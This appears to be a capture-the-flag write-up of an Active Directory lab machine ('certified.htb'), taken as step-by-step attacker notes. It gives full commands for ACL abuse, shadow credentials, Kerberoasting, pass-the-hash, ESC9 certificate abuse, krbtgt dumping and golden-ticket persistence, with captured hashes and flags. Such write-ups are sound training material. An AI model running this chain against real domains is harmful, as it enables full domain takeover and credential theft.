## Testing

Start: 2026-12-02 18:15

IP:
```IP
10.129.231.186
```

Assumed breach credentials:
```Username
judith.mader
```
```Password
judith09
```
---
ports

```
sudo nmap -p- -Pn -n -vv --min-rate=5000 10.129.231.186 -oA network/nmap_ports
```

![](screenshots/01.png)

DNS, Kerberos, RPC, SMB, LDAP, WinRM -> Active Directory Domain Controller

service

```
sudo nmap -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49693,49694,49695,49721,49730 -Pn -n -vv --min-rate=5000 -A 10.129.230.220 -oA network/nmap_service
```

Service scan shows all ports `filtered` and no version / NSE information

Doing NetExec via SMB

```
nxc smb 10.129.231.186 -u 'judith.mader' -p 'judith09'
```

![](screenshots/02.png)

- OS: Windows 10 / Server 2019 Build 17763 x64
- Hostname: `DC01`
- Domain: `certified.htb`
- FQDN: `DC01.certified.htb`

Adding FQDN, Domain, Hostname to `/etc/hosts`

![](screenshots/03.png)

Rerunning nmap scan

![](screenshots/04.png)

Same result. Weird

Enumerating shares

```
nxc smb 10.129.231.186 -u 'judith.mader' -p 'judith09' --shares
```

Common shares (IPS$, NETLOGON, SYSVOL)

LDAP check

```
nxc ldap 10.129.231.186 -u 'judith.mader' -p 'judith09'
```

![](screenshots/05.png)

- No signing No channel binding -> LDAP relay (in hypothetical realistic network)
- Authentication valid via LDAP

BloodHound enumeration

Collecting domain data via LDAP using rusthound collector

```
rusthound-ce -d certified.htb -u 'judith.mader' -p 'judith09' -f DC01 -z
```

`RustHound-CE Enumeration Completed at 09:34:22 on 12/02/26! Happy Graphing!`

Running BH CE web interface and backend with docker

```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker compose up
```

Wait a few seconds to start

(To find password in terminal: Ctrl + Shift + F > "Initial Password")

Browse http://localhost:8080/ui/login and login with `admin:<pass>`

Upload ZIP

Explore > SEARCH > "`judith.mader`" > right click object > Add to Owned

Administration > BloodHound Configuration > Analyze Now

Explore > CYPHER > "Shortest paths from Owned objects"

![](screenshots/06.png)

Chain of ACEs to pivot to other accounts, reaching RMU member and further controls over CA related account (smells ESCx privesc, also machine is called: Certified)

1. `judith.mader` > WriteOwner > `Management` group (add self)
2. `Management` group > GenericWrite > `management_svc` (Shadow Creds)
3. `management_svc` > GenericAll > `ca_operator`

##### 1. `judith.mader` > WriteOwner > `Management` group

Add `judith.mader` to the group

First grant ownership over the target group

```
impacket-owneredit -action write -new-owner 'judith.mader' -target-dn 'CN=Management,CN=Users,DC=certified,DC=htb' 'certified.htb'/'judith.mader':'judith09' -dc-ip DC01
```

![](screenshots/07.png)

Grant full control

```
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'judith.mader' -target-dn 'CN=Management,CN=Users,DC=certified,DC=htb' 'certified.htb'/'judith.mader':'judith09' -dc-ip DC01
```

![](screenshots/08.png)

Add to group using ldap_shell

```
ldap_shell CERTIFIED/judith.mader:judith09 -dc-ip 10.129.231.186
```
```
add_user_to_group judith.mader Management
```

![](screenshots/09.png)

Added

Now can employ the group rights

##### `Management` group > GenericWrite > `management_svc`

As `judith.mader` is now a member of `Management` group can abuse GenericWrite over `management_svc`

Doing shadow credentials technique. Generating key pair, writing public key to account attribute (`msDS-KeyCredentialLink`) and using private key to authenticate using kerberos passwordless login (PKINIT) to recover the target account NTLM hash

```
certipy shadow auto -u judith.mader@certified.htb -p 'judith09' -account management_svc -dc-ip DC01
```

Since shadow credentials works via Kerberos, update clock to sync with KDC

```
sudo ntpdate 10.129.231.186
```

![](screenshots/10.png)

```
certipy shadow auto -u judith.mader@certified.htb -p 'judith09' -account management_svc -dc-ip 10.129.231.186
```

`[-] Got error: createSelfSignedX509Certificate() missing 2 required positional arguments: 'nBefore' and 'nAfter'`

After trying to debug find no way to make it work.

Writing SPN

```
./targetedKerberoast.py -v -d 'certified.htb' -u 'judith.mader' -p 'judith09' -f hashcat --dc-ip DC01 --request-user management_svc --dc-host DC01.certified.htb
```

![](screenshots/11.png)

Saving to file `certified.management_svc.hash`

Trying to crack hash with mode `13100` and rockyou

```
hashcat certified.management_svc.hash -m 13100 rockyou.txt
```

`Exhousted`. Not cracked

Trying shadow creds again now with `pywhisker`

```
python3 pywhisker.py -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add" -v
```

Not working

Checking whether the account is still member of the `Management` group that holds the rights to do this find it is no longer a member

Getting ownership, full control and adding to group again

Doing shadow creds

```
python3 pywhisker.py -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add" -v
```

![](screenshots/12.png)

- Saved cert (`biGJzTRR.pfx`)
- (Password for cert: `LOfB4GKYzIYvMspugN02`)

After errors trying to get TGT with PKINITtools and more errors with certipy as it cant read the identity from cert, troubleshoot it and get the NTLM Hash passing the produced pfx cert

```
certipy auth -domain certified.htb -username 'management_svc' -pfx biGJzTRR.pfx -password 'LOfB4GKYzIYvMspugN02' -dc-ip 10.129.231.186
```

![](screenshots/13.png)

`management_svc` NTLM hash: `aad3b435b51404eeaad3b435b51404ee:a091c1832bcdd4677c28b5a6a1295584`

```
management_svc
```
```NT
a091c1832bcdd4677c28b5a6a1295584
```

##### 3. `management_svc` > GenericAll > `ca_operator`

Changing `ca_operator` password (PtH)

```
pth-net rpc password "ca_operator" "SETp@ss123" -U "CERTIFIED"/"management_svc"%"aad3b435b51404eeaad3b435b51404ee":"a091c1832bcdd4677c28b5a6a1295584" -S "DC01"
```

Checking

```
nxc smb DC01 -u 'ca_operator' -p 'SETp@ss123'
```

![](screenshots/14.png)

Changed

```
ca_operator
```
```
SETp@ss123
```

ACEs chain finished. As `management_svc` is a member of RMU, connecting via WinRM (PtH)

```
evil-winrm -i DC01 -u management_svc -H a091c1832bcdd4677c28b5a6a1295584
```

Connected. Context and proof:

```
whoami ; ipconfig ; type C:\Users\management_svc\Desktop\user.txt
```

![](screenshots/15.png)

Connected as `management_svc` to the target system `DC01` with IP: 10.129.231.186

user.txt: `e47a894c4cfc8045ac8a3fca946c9f67`

Break

Stop: 20:15

Start: 8:40

Adding all compromised objects to BloodHound and refreshing (Analyze Now)

Searching for `ca_operator` outbound controls

![](screenshots/16.png)

Enrollment rights over certificate template `CERTIFIEDAUTHENTICATION`

Enumerating ADCS and templates with certipy

```
certipy find -u 'ca_operator' -p 'SETp@ss123' -target 10.129.231.186 -vulnerable
```

![](screenshots/17.png)

- CA: `certified-DC01-CA`
- Output file: `20261203034128_Certipy.txt`

```
batcat 20261203034128_Certipy.txt
```

![](screenshots/18.png)

- Template name: `CertifiedAuthentication`
- Usage: `Client Authentication`
- Enrollment rights: `operator ca` (`ca_operator`, confirmed earlier with BH)
- Vulnerability: ESC9

ESC9: The template is configured to omit SID security extension. Lacking that strong identifier, the domain controller falls back from strong (SID-based) certificate mapping to weak UPN mapping. 

As I have GenericAll permission as `management_svc` over the account with enrollment rights to a Client Auth template `ca_operator`, im able to write the account attributes. This 2 conditions can be abused by writing administrator UPN to the target account with enrollment rights (`ca_operator`) and request a certificate that points at administrator UPN, authenticating as it. After having the certificate, must revert targeted account UPN back to normal to avoid UPN duplication conflict, if not done, the legitimate administrator and targeted account (now with written UPN) would have same UPN, causing errors. Then can authenticate with the certificate and return the administrator NTLM hash.

Writing administrator UPN to `ca_operator`

```
certipy account -u 'management_svc' -hashes 'aad3b435b51404eeaad3b435b51404ee':'a091c1832bcdd4677c28b5a6a1295584' -dc-ip 10.129.231.186 -user ca_operator -upn administrator update
```

![](screenshots/19.png)

Request certificate

```
certipy req -u ca_operator -p 'SETp@ss123' -ca 'certified-DC01-CA' -template 'CertifiedAuthentication' -upn administrator -dc-ip 10.129.231.186 -dc-host DC01
```

![](screenshots/20.png)

`administrator.pfx`

Reverting UPN back to normal

```
certipy account -u 'management_svc' -hashes 'aad3b435b51404eeaad3b435b51404ee':'a091c1832bcdd4677c28b5a6a1295584' -dc-ip 10.129.231.186 -user ca_operator -upn ca_operator update
```

![](screenshots/21.png)

Authenticate with administrator certificate

```
certipy auth -dc-ip 10.129.231.186 -pfx administrator.pfx -username administrator -domain certified.htb
```

![](screenshots/22.png)

Returned administrator NTLM hash

```
Administrator
```
```NTLM
aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34
```

Connecting to target system via WinRM (PtH)

```
evil-winrm -i DC01 -u administrator -H 0d5b49608bbce1751f708748f67e2d34
```

Connected. Context and proof

```
whoami ; ipconfig ; type C:\Users\Administrator\Desktop\root.txt
```

![](screenshots/23.png)

Connected as administrator (DA) to target system `DC01` with IP: 10.129.231.186

root.txt: `8fe280d61ccc6e337bd830314442e743`

End: 2026-12-02 21:10

Post-exploitation

Replicating domain credentials, targeting only `krbtgt` account NTLM hash with impacket secretsdump

```
impacket-secretsdump CERTIFIED/administrator@DC01.certified.htb -hashes aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34 -just-dc-user krbtgt
```

![](screenshots/24.png)

```
krbtgt
```
```NTLM
aad3b435b51404eeaad3b435b51404ee:41c6e6d9e7fe3f175b42df14a3815969
```

(DES encrypted keys present)

Once having `krbtgt` controlled can request a golden ticket for administrator (DA) to enable future (simulated/hypothetical) persistence

First, get domain SID

```
(Get-ADDomain).DomainSID.Value
```

![](screenshots/25.png)

SID: `S-1-5-21-729746778-2675978091-3820388244`

Request golden ticket

```
impacket-ticketer -nthash 41c6e6d9e7fe3f175b42df14a3815969 -domain-sid S-1-5-21-729746778-2675978091-3820388244 -domain certified.htb Administrator
```

![](screenshots/26.png)

`Administrator.ccache`

`/etc/krb5.conf` must be configured

```
[libdefaults]
    default_realm = CERTIFIED.HTB
    dns_lookup_kdc = false
    dns_lookup_realm = false

[realms]
    CERTIFIED.HTB = {
        kdc = DC01.CERTIFIED.HTB
        admin_server = DC01.CERTIFIED.HTB
    }

[domain_realm]
    .CERTIFIED.HTB = CERTIFIED.HTB
    CERTIFIED.HTB = CERTIFIED.HTB
```

Use the golden ticket to connect as administrator via WinRM

```
export KRB5CCNAME=Administrator.ccache
evil-winrm -r certified.htb -K Administrator.ccache -i DC01.certified.htb
```

![](screenshots/27.png)

`TGT has been revoked`. KDC is rejecting the forged ticket

Forge with aes256 Key instead of Hash

`krbtgt` aes256 key:
```
cb9001c5adc47b87a45b7eaf0e9cdd207a8fe7224007fde96bb55ee9063c5b89
```

```
impacket-ticketer -aesKey 'cb9001c5adc47b87a45b7eaf0e9cdd207a8fe7224007fde96bb55ee9063c5b89' -domain-sid S-1-5-21-729746778-2675978091-3820388244 -domain certified.htb Administrator
```

Exporting new ticket and trying to connect again

```
export KRB5CCNAME=Administrator.ccache
evil-winrm -r certified.htb -K Administrator.ccache -i DC01.certified.htb
```

![](screenshots/28.png)

Connected as administrator (DA) to target system `DC01` with IP: 10.129.231.186

Having `krbtgt` account controlled enables persistence as the attacker can forge tickets offline that allow arbitrary identity and group membership, with long lifetime (10 years) and surviving account password resets. This is essentially game over for the domain until `krbtgt` account password is rotated twice, and of course all compromised domain account passwords.

---
#### Post-testing
##### Timeframe
Start: 2026-12-02 18:15

Stop: 2026-12-02 20:15

Start: 2026-12-02 8:40

End: 2026-12-02 21:10

Total time: 2h 55min

Total active testing time: 2h 30min
##### Techniques
- ACL abuses:
	- **WriteOwner** over group -> Grant ownership, Full control and Add to group)
	- **GenericWrite** over user -> Shadow Credentials
	- **GenericAll** over user -> Change password
- **ESC9** UPN mapping + Write control (example: **GenericAll**) over account with Client Auth template enrollment rights:
	1. Set Admin UPN to target account with Client Auth enrollment rights
	2. Request cert for Client Auth template (now with UPN pointing to Admin)
	3. Revert modified account UPN back to normal
	4. Authenticate using admin cert -> Admin NTLM hash
- Post-exploitation & persistance, forgging a golden ticket for DA using `krbtgt` aes256 key. (Target KDC rejects RC4 encrypted tickets forged with NT hash)
